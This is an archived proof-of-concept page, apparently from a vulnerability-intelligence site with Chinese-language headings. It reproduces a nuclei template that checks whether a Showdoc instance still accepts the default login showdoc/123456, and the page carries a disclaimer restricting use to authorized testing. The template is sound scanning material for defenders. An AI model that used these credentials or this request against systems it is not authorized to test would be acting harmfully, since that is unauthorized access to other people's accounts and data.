---
title: 'showdoc-default-login: Showdoc Default Login'
cve: ''
severity: 中危
type: ''
vendor: star7th
product: Showdoc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/showdoc/showdoc-default-login.yaml
biupoc_url: https://poc.biu.life/ti/-E5OnDU65YhmFqlQ0JPVzmy9SUzsDz2SN2bBSgDF1rerfiu5lBYg7lsf-wiVyRzfZQS79dwveRR-
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/showdoc/showdoc-default-login.yaml
- https://github.com/star7th/showdoc/blob/master/documentation/en/AutoInstall.md
- https://zeabur.com/templates/YFU9AO
- https://mariushosting.com/how-to-install-showdoc-on-your-synology-nas/
- https://github.com/star7th/showdoc/blob/master/documentation/en/ByDocker.md
- https://li6.cc/index/article/details/id/308
- https://github.com/star7th/showdoc/issues/38
- https://huntr.com/bounties/fe9b32a2-67af-4882-826a-72c54188540a
---

# showdoc-default-login: Showdoc Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-E5OnDU65YhmFqlQ0JPVzmy9SUzsDz2SN2bBSgDF1rerfiu5lBYg7lsf-wiVyRzfZQS79dwveRR-) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Showdoc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Showdoc default credentials were discovered.

## PoC

```yaml
id: showdoc-default-login

info:
  name: Showdoc Default Login
  author: pikpikcu
  severity: medium
  description: Showdoc default credentials were discovered.
  reference:
    - https://blog.star7th.com/2016/05/2007.html
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:N/A:N
    cvss-score: 5.8
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: showdoc,default-login,vuln

http:
  - raw:
      - |
        POST /server/index.php?s=/api/user/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded;charset=UTF-8

        username={{username}}&password={{password}}&v_code=

    payloads:
      username:
        - showdoc
      password:
        - 123456
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - '"username":"showdoc"'
          - '"user_token":'
        condition: and

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100fe18d60b411c1c7b6be72204ac241768d197834d51765f3a4193412e2a140e1b022100cab7b9ab9bf74e5aaed69dd93183d9b879f76e77ec207770e642979088478784:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_showdoc-default-login-showdoc-default-login.yaml`](../../pocs/2025/2025_showdoc-default-login-showdoc-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/showdoc/showdoc-default-login.yaml
- https://github.com/star7th/showdoc/blob/master/documentation/en/AutoInstall.md
- https://zeabur.com/templates/YFU9AO
- https://mariushosting.com/how-to-install-showdoc-on-your-synology-nas/
- https://github.com/star7th/showdoc/blob/master/documentation/en/ByDocker.md
- https://li6.cc/index/article/details/id/308
- https://github.com/star7th/showdoc/issues/38
- https://huntr.com/bounties/fe9b32a2-67af-4882-826a-72c54188540a
